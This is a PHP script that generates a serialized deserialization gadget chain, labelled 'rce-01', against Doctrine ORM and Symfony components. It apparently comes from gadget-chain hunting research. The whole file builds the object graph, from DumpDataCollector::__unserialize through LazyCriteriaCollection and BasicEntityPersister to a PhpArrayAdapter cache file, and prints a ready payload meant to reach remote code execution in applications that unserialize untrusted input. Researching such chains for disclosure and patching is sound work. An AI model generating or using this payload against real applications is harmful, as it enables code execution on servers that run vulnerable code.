<?php
/**
 * PHP deserialization-chain payload generator
 * project: doctrine  chain: rce-01
 * chain: Symfony\Component\HttpKernel\DataCollector\DumpDataCollector::__unserialize` (`DumpDataCollector.php:192-204`) → Doctrine\ORM\LazyCriteriaCollection::offsetGet` -> `AbstractLazyCollection::initialize` -> `LazyCriteriaCollection::doInitialize:91` -> `BasicEntityPersister::loadCriteria:878` -> `getSel
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-01.php > payload.ser
 */

namespace Symfony\Component\HttpKernel\DataCollector {
#[\AllowDynamicProperties]
class DumpDataCollector {
    public $data;
}
}

namespace Doctrine\ORM {
#[\AllowDynamicProperties]
class LazyCriteriaCollection {
    public $initialized;
    public $count;
    public $entityPersister;
    public $criteria;
}

#[\AllowDynamicProperties]
class EntityManager {
    public $metadataFactory;
    public $expressionBuilder;
    public $closed;
    public $filterCollection;
    public $cache;
    public $conn;
    public $config;
}

#[\AllowDynamicProperties]
class Configuration {
    public $middlewares;
    public $resultCache;
    public $schemaAssetsFilter;
    public $autoCommit;
    public $schemaManagerFactory;
    public $attributes;
    public $identityGenerationPreferences;
}
}

namespace Doctrine\ORM\Persisters\Entity {
#[\AllowDynamicProperties]
class BasicEntityPersister {
    public $platform;
    public $queuedInserts;
    public $columnTypes;
    public $quotedColumns;
    public $quoteStrategy;
    public $currentPersisterContext;
    public $limitsHandlingContext;
    public $noLimitsContext;
    public $filterHash;
    public $em;
    public $class;
}

#[\AllowDynamicProperties]
class CachedPersisterContext {
    public $selectColumnListSql;
    public $selectJoinSql;
    public $sqlAliasCounter;
    public $sqlTableAliases;
    public $class;
    public $rsm;
    public $handlesLimits;
}
}

namespace Doctrine\DBAL\Platforms {
#[\AllowDynamicProperties]
class SQLitePlatform {
    public $doctrineTypeMapping;
    public $_keywords;
    public $unquotedIdentifierFolding;
}
}

namespace Doctrine\ORM\Mapping {
#[\AllowDynamicProperties]
class DefaultQuoteStrategy {
}

#[\AllowDynamicProperties]
class ClassMetadata {
    public $associationMappings;
    public $columnNames;
    public $fieldMappings;
    public $fieldNames;
    public $embeddedClasses;
    public $identifier;
    public $identifierPositions;
    public $isIdentifierComposite;
    public $name;
    public $namespace;
    public $table;
    public $rootEntityName;
}

#[\AllowDynamicProperties]
class ManyToOneAssociationMapping {
    public $fieldName;
    public $sourceEntity;
    public $targetEntity;
    public $joinColumns;
    public $joinColumnFieldNames;
    public $sourceToTargetKeyColumns;
    public $targetToSourceKeyColumns;
}

#[\AllowDynamicProperties]
class ClassMetadataFactory {
    public $cacheSalt;
    public $cache;
    public $loadedMetadata;
    public $initialized;
    public $reflectionService;
    public $proxyClassNameResolver;
    public $em;
    public $targetPlatform;
    public $driver;
    public $eventDispatcher;
    public $embeddablesActiveNesting;
}

#[\AllowDynamicProperties]
class FieldMapping {
    public $type;
    public $fieldName;
    public $columnName;
}

#[\AllowDynamicProperties]
class DefaultNamingStrategy {
}
}

namespace Doctrine\ORM\Query {
#[\AllowDynamicProperties]
class ResultSetMapping {
    public $isMixed;
    public $isSelect;
    public $aliasMap;
    public $partialAliases;
    public $relationMap;
    public $parentAliasMap;
    public $fieldMappings;
    public $columnAliasMappings;
    public $scalarMappings;
    public $enumMappings;
    public $typeMappings;
    public $entityMappings;
    public $metaMappings;
    public $columnOwnerMap;
    public $discriminatorColumns;
    public $indexByMap;
    public $declaringClasses;
    public $isIdentifierColumn;
    public $newObjectMappings;
    public $newObject;
    public $nestedNewObjectArguments;
    public $metadataParameterMapping;
    public $discriminatorParameters;
    public $nestedEntities;
}

#[\AllowDynamicProperties]
class FilterCollection {
    public $enabledFilters;
    public $filterHash;
    public $suspendedFilters;
    public $filtersState;
}
}

namespace Symfony\Component\Cache\Adapter {
#[\AllowDynamicProperties]
class PhpArrayAdapter {
    public $file;
    public $computing;
    public $pool;
}
}

namespace Symfony\Component\Cache\Messenger {
#[\AllowDynamicProperties]
class EarlyExpirationMessage {
    public $item;
    public $pool;
    public $callback;
}
}

namespace Symfony\Component\Cache {
#[\AllowDynamicProperties]
class CacheItem {
    public $key;
    public $value;
    public $isHit;
    public $expiry;
    public $metadata;
    public $newMetadata;
    public $innerItem;
    public $poolHash;
    public $isTaggable;
    public $clock;
}
}

namespace Doctrine\DBAL {
#[\AllowDynamicProperties]
class Connection {
    public $_conn;
    public $autoCommit;
    public $transactionNestingLevel;
    public $transactionIsolationLevel;
    public $platform;
    public $exceptionConverter;
    public $parser;
    public $isRollbackOnly;
}
}

namespace Doctrine\Common\Collections {
#[\AllowDynamicProperties]
class Criteria {
    public $orderings;
    public $firstResult;
    public $maxResults;
    public $expression;
}
}

namespace Doctrine\DBAL\Schema\Name {
enum UnquotedIdentifierFolding {
    // enum stub (real enum wins once loaded via bootstrap)
    case NONE;
}
}

namespace {
define('HUNT_ENUM_DEDUP', true);  // this chain: enums deduped by value (r:n)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/doctrine/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector'))->newInstanceWithoutConstructor();
$v1->__props = ["data"];
$v3 = (new \ReflectionClass('Doctrine\\ORM\\LazyCriteriaCollection'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00*\x00initialized", "\x00Doctrine\\ORM\\LazyCriteriaCollection\x00count", "\x00*\x00entityPersister", "\x00*\x00criteria"];
setp($v3, "initialized", false);
setp($v3, "count", null);
$v6 = (new \ReflectionClass('Doctrine\\ORM\\Persisters\\Entity\\BasicEntityPersister'))->newInstanceWithoutConstructor();
$v6->__props = ["\x00*\x00platform", "\x00*\x00queuedInserts", "\x00*\x00columnTypes", "\x00*\x00quotedColumns", "\x00*\x00quoteStrategy", "\x00*\x00currentPersisterContext", "\x00Doctrine\\ORM\\Persisters\\Entity\\BasicEntityPersister\x00limitsHandlingContext", "\x00Doctrine\\ORM\\Persisters\\Entity\\BasicEntityPersister\x00noLimitsContext", "\x00Doctrine\\ORM\\Persisters\\Entity\\BasicEntityPersister\x00filterHash", "\x00*\x00em", "\x00*\x00class"];
$v7 = (new \ReflectionClass('Doctrine\\DBAL\\Platforms\\SQLitePlatform'))->newInstanceWithoutConstructor();
$v7->__props = ["\x00*\x00doctrineTypeMapping", "\x00*\x00_keywords", "\x00Doctrine\\DBAL\\Platforms\\AbstractPlatform\x00unquotedIdentifierFolding"];
setp($v7, "doctrineTypeMapping", null);
setp($v7, "_keywords", null);
$v10 = enum_of(\Doctrine\DBAL\Schema\Name\UnquotedIdentifierFolding::NONE);
setp($v7, "unquotedIdentifierFolding", $v10);
setp($v6, "platform", $v7);
setp($v6, "queuedInserts", []);
setp($v6, "columnTypes", []);
setp($v6, "quotedColumns", []);
$v14 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\DefaultQuoteStrategy'))->newInstanceWithoutConstructor();
$v14->__props = [];
setp($v6, "quoteStrategy", $v14);
$v15 = (new \ReflectionClass('Doctrine\\ORM\\Persisters\\Entity\\CachedPersisterContext'))->newInstanceWithoutConstructor();
$v15->__props = ["selectColumnListSql", "selectJoinSql", "sqlAliasCounter", "sqlTableAliases", "class", "rsm", "handlesLimits"];
setp($v15, "selectColumnListSql", null);
setp($v15, "selectJoinSql", null);
setp($v15, "sqlAliasCounter", 0);
setp($v15, "sqlTableAliases", []);
$v20 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\ClassMetadata'))->newInstanceWithoutConstructor();
$v20->__props = ["associationMappings", "columnNames", "fieldMappings", "fieldNames", "embeddedClasses", "identifier", "identifierPositions", "isIdentifierComposite", "name", "namespace", "table", "rootEntityName"];
$v22 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\ManyToOneAssociationMapping'))->newInstanceWithoutConstructor();
$v22->__props = ["fieldName", "sourceEntity", "targetEntity", "joinColumns", "joinColumnFieldNames", "sourceToTargetKeyColumns", "targetToSourceKeyColumns"];
setp($v22, "fieldName", "assoc");
setp($v22, "sourceEntity", "HuntRootEntity");
setp($v22, "targetEntity", "Doctrine\\ORM\\Query\\ResultSetMappingBuilder");
setp($v22, "joinColumns", []);
setp($v22, "joinColumnFieldNames", []);
setp($v22, "sourceToTargetKeyColumns", []);
setp($v22, "targetToSourceKeyColumns", []);
setp($v20, "associationMappings", ["assoc" => $v22]);
setp($v20, "columnNames", []);
setp($v20, "fieldMappings", []);
setp($v20, "fieldNames", []);
setp($v20, "embeddedClasses", []);
setp($v20, "identifier", []);
setp($v20, "identifierPositions", []);
setp($v20, "isIdentifierComposite", false);
setp($v20, "name", "HuntRootEntity");
setp($v20, "namespace", null);
setp($v20, "table", ["name" => "hunt_root"]);
setp($v20, "rootEntityName", "HuntRootEntity");
setp($v15, "class", $v20);
$v42 = (new \ReflectionClass('Doctrine\\ORM\\Query\\ResultSetMapping'))->newInstanceWithoutConstructor();
$v42->__props = ["isMixed", "isSelect", "aliasMap", "partialAliases", "relationMap", "parentAliasMap", "fieldMappings", "columnAliasMappings", "scalarMappings", "enumMappings", "typeMappings", "entityMappings", "metaMappings", "columnOwnerMap", "discriminatorColumns", "indexByMap", "declaringClasses", "isIdentifierColumn", "newObjectMappings", "newObject", "nestedNewObjectArguments", "metadataParameterMapping", "discriminatorParameters", "nestedEntities"];
setp($v42, "isMixed", false);
setp($v42, "isSelect", true);
setp($v42, "aliasMap", []);
setp($v42, "partialAliases", []);
setp($v42, "relationMap", []);
setp($v42, "parentAliasMap", []);
setp($v42, "fieldMappings", []);
setp($v42, "columnAliasMappings", []);
setp($v42, "scalarMappings", []);
setp($v42, "enumMappings", []);
setp($v42, "typeMappings", []);
setp($v42, "entityMappings", []);
setp($v42, "metaMappings", []);
setp($v42, "columnOwnerMap", []);
setp($v42, "discriminatorColumns", []);
setp($v42, "indexByMap", []);
setp($v42, "declaringClasses", []);
setp($v42, "isIdentifierColumn", []);
setp($v42, "newObjectMappings", []);
setp($v42, "newObject", []);
setp($v42, "nestedNewObjectArguments", []);
setp($v42, "metadataParameterMapping", []);
setp($v42, "discriminatorParameters", []);
setp($v42, "nestedEntities", []);
setp($v15, "rsm", $v42);
setp($v15, "handlesLimits", false);
setp($v6, "currentPersisterContext", $v15);
$v68 = (new \ReflectionClass('Doctrine\\ORM\\Persisters\\Entity\\CachedPersisterContext'))->newInstanceWithoutConstructor();
$v68->__props = ["selectColumnListSql", "selectJoinSql", "sqlAliasCounter", "sqlTableAliases", "class", "rsm", "handlesLimits"];
setp($v68, "selectColumnListSql", null);
setp($v68, "selectJoinSql", null);
setp($v68, "sqlAliasCounter", 0);
setp($v68, "sqlTableAliases", []);
setp($v68, "class", $v20);
$v74 = (new \ReflectionClass('Doctrine\\ORM\\Query\\ResultSetMapping'))->newInstanceWithoutConstructor();
$v74->__props = ["isMixed", "isSelect", "aliasMap", "partialAliases", "relationMap", "parentAliasMap", "fieldMappings", "columnAliasMappings", "scalarMappings", "enumMappings", "typeMappings", "entityMappings", "metaMappings", "columnOwnerMap", "discriminatorColumns", "indexByMap", "declaringClasses", "isIdentifierColumn", "newObjectMappings", "newObject", "nestedNewObjectArguments", "metadataParameterMapping", "discriminatorParameters", "nestedEntities"];
setp($v74, "isMixed", false);
setp($v74, "isSelect", true);
setp($v74, "aliasMap", []);
setp($v74, "partialAliases", []);
setp($v74, "relationMap", []);
setp($v74, "parentAliasMap", []);
setp($v74, "fieldMappings", []);
setp($v74, "columnAliasMappings", []);
setp($v74, "scalarMappings", []);
setp($v74, "enumMappings", []);
setp($v74, "typeMappings", []);
setp($v74, "entityMappings", []);
setp($v74, "metaMappings", []);
setp($v74, "columnOwnerMap", []);
setp($v74, "discriminatorColumns", []);
setp($v74, "indexByMap", []);
setp($v74, "declaringClasses", []);
setp($v74, "isIdentifierColumn", []);
setp($v74, "newObjectMappings", []);
setp($v74, "newObject", []);
setp($v74, "nestedNewObjectArguments", []);
setp($v74, "metadataParameterMapping", []);
setp($v74, "discriminatorParameters", []);
setp($v74, "nestedEntities", []);
setp($v68, "rsm", $v74);
setp($v68, "handlesLimits", true);
setp($v6, "limitsHandlingContext", $v68);
setp($v6, "noLimitsContext", $v15);
setp($v6, "filterHash", null);
$v102 = (new \ReflectionClass('Doctrine\\ORM\\EntityManager'))->newInstanceWithoutConstructor();
$v102->__props = ["\x00Doctrine\\ORM\\EntityManager\x00metadataFactory", "\x00Doctrine\\ORM\\EntityManager\x00expressionBuilder", "\x00Doctrine\\ORM\\EntityManager\x00closed", "\x00Doctrine\\ORM\\EntityManager\x00filterCollection", "\x00Doctrine\\ORM\\EntityManager\x00cache", "\x00Doctrine\\ORM\\EntityManager\x00conn", "\x00Doctrine\\ORM\\EntityManager\x00config"];
$v103 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\ClassMetadataFactory'))->newInstanceWithoutConstructor();
$v103->__props = ["\x00*\x00cacheSalt", "\x00Doctrine\\Persistence\\Mapping\\AbstractClassMetadataFactory\x00cache", "\x00Doctrine\\Persistence\\Mapping\\AbstractClassMetadataFactory\x00loadedMetadata", "\x00*\x00initialized", "\x00Doctrine\\Persistence\\Mapping\\AbstractClassMetadataFactory\x00reflectionService", "\x00Doctrine\\Persistence\\Mapping\\AbstractClassMetadataFactory\x00proxyClassNameResolver", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00em", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00targetPlatform", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00driver", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00eventDispatcher", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00embeddablesActiveNesting"];
setp($v103, "cacheSalt", "__CLASSMETADATA__");
$v105 = (new \ReflectionClass('Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter'))->newInstanceWithoutConstructor();
$v105->__props = ["\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00file", "\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00computing", "\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00pool"];
setp($v105, "file", "/data/phpggc-hunt/projects/doctrine/exh/tmp/rce-01-fixture.php");
setp($v105, "computing", []);
$v108 = (new \ReflectionClass('Symfony\\Component\\Cache\\Messenger\\EarlyExpirationMessage'))->newInstanceWithoutConstructor();
$v108->__props = ["\x00Symfony\\Component\\Cache\\Messenger\\EarlyExpirationMessage\x00item", "\x00Symfony\\Component\\Cache\\Messenger\\EarlyExpirationMessage\x00pool", "\x00Symfony\\Component\\Cache\\Messenger\\EarlyExpirationMessage\x00callback"];
$v109 = (new \ReflectionClass('Symfony\\Component\\Cache\\CacheItem'))->newInstanceWithoutConstructor();
$v109->__props = ["\x00*\x00key", "\x00*\x00value", "\x00*\x00isHit", "\x00*\x00expiry", "\x00*\x00metadata", "\x00*\x00newMetadata", "\x00*\x00innerItem", "\x00*\x00poolHash", "\x00*\x00isTaggable", "\x00*\x00clock"];
setp($v109, "key", "k");
$v111 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\ClassMetadata'))->newInstanceWithoutConstructor();
$v111->__props = ["associationMappings", "columnNames", "fieldMappings", "fieldNames", "embeddedClasses", "identifier", "identifierPositions", "isIdentifierComposite", "name", "namespace", "rootEntityName"];
setp($v111, "associationMappings", []);
setp($v111, "columnNames", []);
$v115 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\FieldMapping'))->newInstanceWithoutConstructor();
$v115->__props = ["type", "fieldName", "columnName"];
setp($v115, "type", "string");
setp($v115, "fieldName", "columnOwnerMap");
setp($v115, "columnName", "HUNTCOL");
setp($v111, "fieldMappings", ["columnOwnerMap" => $v115]);
setp($v111, "fieldNames", []);
setp($v111, "embeddedClasses", []);
setp($v111, "identifier", []);
setp($v111, "identifierPositions", []);
setp($v111, "isIdentifierComposite", false);
setp($v111, "name", "Doctrine\\ORM\\Query\\ResultSetMappingBuilder");
setp($v111, "namespace", null);
setp($v111, "rootEntityName", "Doctrine\\ORM\\Query\\ResultSetMappingBuilder");
setp($v109, "value", $v111);
setp($v109, "isHit", true);
setp($v109, "expiry", null);
setp($v109, "metadata", []);
setp($v109, "newMetadata", []);
setp($v109, "innerItem", null);
setp($v109, "poolHash", null);
setp($v109, "isTaggable", false);
setp($v109, "clock", null);
setp($v108, "item", $v109);
setp($v108, "pool", "p");
setp($v108, "callback", "c");
setp($v105, "pool", $v108);
setp($v103, "cache", $v105);
setp($v103, "loadedMetadata", []);
setp($v103, "initialized", false);
setp($v103, "reflectionService", null);
setp($v103, "proxyClassNameResolver", null);
$v141 = (new \ReflectionClass('Doctrine\\ORM\\EntityManager'))->newInstanceWithoutConstructor();
$v141->__props = ["\x00Doctrine\\ORM\\EntityManager\x00metadataFactory", "\x00Doctrine\\ORM\\EntityManager\x00expressionBuilder", "\x00Doctrine\\ORM\\EntityManager\x00closed", "\x00Doctrine\\ORM\\EntityManager\x00filterCollection", "\x00Doctrine\\ORM\\EntityManager\x00cache", "\x00Doctrine\\ORM\\EntityManager\x00conn", "\x00Doctrine\\ORM\\EntityManager\x00config"];
setp($v141, "metadataFactory", $v103);
setp($v141, "expressionBuilder", null);
setp($v141, "closed", false);
$v145 = (new \ReflectionClass('Doctrine\\ORM\\Query\\FilterCollection'))->newInstanceWithoutConstructor();
$v145->__props = ["\x00Doctrine\\ORM\\Query\\FilterCollection\x00enabledFilters", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00filterHash", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00suspendedFilters", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00filtersState"];
setp($v145, "enabledFilters", []);
setp($v145, "filterHash", "");
setp($v145, "suspendedFilters", []);
setp($v145, "filtersState", 1);
setp($v141, "filterCollection", $v145);
setp($v141, "cache", null);
$v151 = (new \ReflectionClass('Doctrine\\DBAL\\Connection'))->newInstanceWithoutConstructor();
$v151->__props = ["\x00*\x00_conn", "\x00Doctrine\\DBAL\\Connection\x00autoCommit", "\x00Doctrine\\DBAL\\Connection\x00transactionNestingLevel", "\x00Doctrine\\DBAL\\Connection\x00transactionIsolationLevel", "\x00Doctrine\\DBAL\\Connection\x00platform", "\x00Doctrine\\DBAL\\Connection\x00exceptionConverter", "\x00Doctrine\\DBAL\\Connection\x00parser", "\x00Doctrine\\DBAL\\Connection\x00isRollbackOnly"];
setp($v151, "_conn", null);
setp($v151, "autoCommit", true);
setp($v151, "transactionNestingLevel", 0);
setp($v151, "transactionIsolationLevel", null);
$v156 = (new \ReflectionClass('Doctrine\\DBAL\\Platforms\\SQLitePlatform'))->newInstanceWithoutConstructor();
$v156->__props = ["\x00*\x00doctrineTypeMapping", "\x00*\x00_keywords", "\x00Doctrine\\DBAL\\Platforms\\AbstractPlatform\x00unquotedIdentifierFolding"];
setp($v156, "doctrineTypeMapping", null);
setp($v156, "_keywords", null);
setp($v156, "unquotedIdentifierFolding", $v10);
setp($v151, "platform", $v156);
setp($v151, "exceptionConverter", null);
setp($v151, "parser", null);
setp($v151, "isRollbackOnly", false);
setp($v141, "conn", $v151);
$v163 = (new \ReflectionClass('Doctrine\\ORM\\Configuration'))->newInstanceWithoutConstructor();
$v163->__props = ["\x00Doctrine\\DBAL\\Configuration\x00middlewares", "\x00Doctrine\\DBAL\\Configuration\x00resultCache", "\x00*\x00schemaAssetsFilter", "\x00*\x00autoCommit", "\x00Doctrine\\DBAL\\Configuration\x00schemaManagerFactory", "\x00*\x00attributes", "\x00Doctrine\\ORM\\Configuration\x00identityGenerationPreferences"];
setp($v163, "middlewares", []);
setp($v163, "resultCache", null);
setp($v163, "schemaAssetsFilter", null);
setp($v163, "autoCommit", true);
setp($v163, "schemaManagerFactory", null);
$v170 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\DefaultNamingStrategy'))->newInstanceWithoutConstructor();
$v170->__props = [];
setp($v163, "attributes", ["namingStrategy" => $v170, "typedFieldMapper" => null]);
setp($v163, "identityGenerationPreferences", []);
setp($v141, "config", $v163);
setp($v103, "em", $v141);
setp($v103, "targetPlatform", null);
setp($v103, "driver", null);
setp($v103, "eventDispatcher", null);
setp($v103, "embeddablesActiveNesting", []);
setp($v102, "metadataFactory", $v103);
setp($v102, "expressionBuilder", null);
setp($v102, "closed", false);
$v179 = (new \ReflectionClass('Doctrine\\ORM\\Query\\FilterCollection'))->newInstanceWithoutConstructor();
$v179->__props = ["\x00Doctrine\\ORM\\Query\\FilterCollection\x00enabledFilters", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00filterHash", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00suspendedFilters", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00filtersState"];
setp($v179, "enabledFilters", []);
setp($v179, "filterHash", "");
setp($v179, "suspendedFilters", []);
setp($v179, "filtersState", 1);
setp($v102, "filterCollection", $v179);
setp($v102, "cache", null);
$v185 = (new \ReflectionClass('Doctrine\\DBAL\\Connection'))->newInstanceWithoutConstructor();
$v185->__props = ["\x00*\x00_conn", "\x00Doctrine\\DBAL\\Connection\x00autoCommit", "\x00Doctrine\\DBAL\\Connection\x00transactionNestingLevel", "\x00Doctrine\\DBAL\\Connection\x00transactionIsolationLevel", "\x00Doctrine\\DBAL\\Connection\x00platform", "\x00Doctrine\\DBAL\\Connection\x00exceptionConverter", "\x00Doctrine\\DBAL\\Connection\x00parser", "\x00Doctrine\\DBAL\\Connection\x00isRollbackOnly"];
setp($v185, "_conn", null);
setp($v185, "autoCommit", true);
setp($v185, "transactionNestingLevel", 0);
setp($v185, "transactionIsolationLevel", null);
$v190 = (new \ReflectionClass('Doctrine\\DBAL\\Platforms\\SQLitePlatform'))->newInstanceWithoutConstructor();
$v190->__props = ["\x00*\x00doctrineTypeMapping", "\x00*\x00_keywords", "\x00Doctrine\\DBAL\\Platforms\\AbstractPlatform\x00unquotedIdentifierFolding"];
setp($v190, "doctrineTypeMapping", null);
setp($v190, "_keywords", null);
setp($v190, "unquotedIdentifierFolding", $v10);
setp($v185, "platform", $v190);
setp($v185, "exceptionConverter", null);
setp($v185, "parser", null);
setp($v185, "isRollbackOnly", false);
setp($v102, "conn", $v185);
$v197 = (new \ReflectionClass('Doctrine\\ORM\\Configuration'))->newInstanceWithoutConstructor();
$v197->__props = ["\x00Doctrine\\DBAL\\Configuration\x00middlewares", "\x00Doctrine\\DBAL\\Configuration\x00resultCache", "\x00*\x00schemaAssetsFilter", "\x00*\x00autoCommit", "\x00Doctrine\\DBAL\\Configuration\x00schemaManagerFactory", "\x00*\x00attributes", "\x00Doctrine\\ORM\\Configuration\x00identityGenerationPreferences"];
setp($v197, "middlewares", []);
setp($v197, "resultCache", null);
setp($v197, "schemaAssetsFilter", null);
setp($v197, "autoCommit", true);
setp($v197, "schemaManagerFactory", null);
$v204 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\DefaultNamingStrategy'))->newInstanceWithoutConstructor();
$v204->__props = [];
setp($v197, "attributes", ["namingStrategy" => $v204, "typedFieldMapper" => null]);
setp($v197, "identityGenerationPreferences", []);
setp($v102, "config", $v197);
setp($v6, "em", $v102);
setp($v6, "class", $v20);
setp($v3, "entityPersister", $v6);
$v208 = (new \ReflectionClass('Doctrine\\Common\\Collections\\Criteria'))->newInstanceWithoutConstructor();
$v208->__props = ["\x00Doctrine\\Common\\Collections\\Criteria\x00orderings", "\x00Doctrine\\Common\\Collections\\Criteria\x00firstResult", "\x00Doctrine\\Common\\Collections\\Criteria\x00maxResults", "\x00Doctrine\\Common\\Collections\\Criteria\x00expression"];
setp($v208, "orderings", []);
setp($v208, "firstResult", 0);
setp($v208, "maxResults", null);
setp($v208, "expression", null);
setp($v3, "criteria", $v208);
setp($v1, "data", [0 => $v3, 1 => false, 2 => null, 3 => false, 4 => "UTF-8"]);

echo hunt_ws($v1);
}
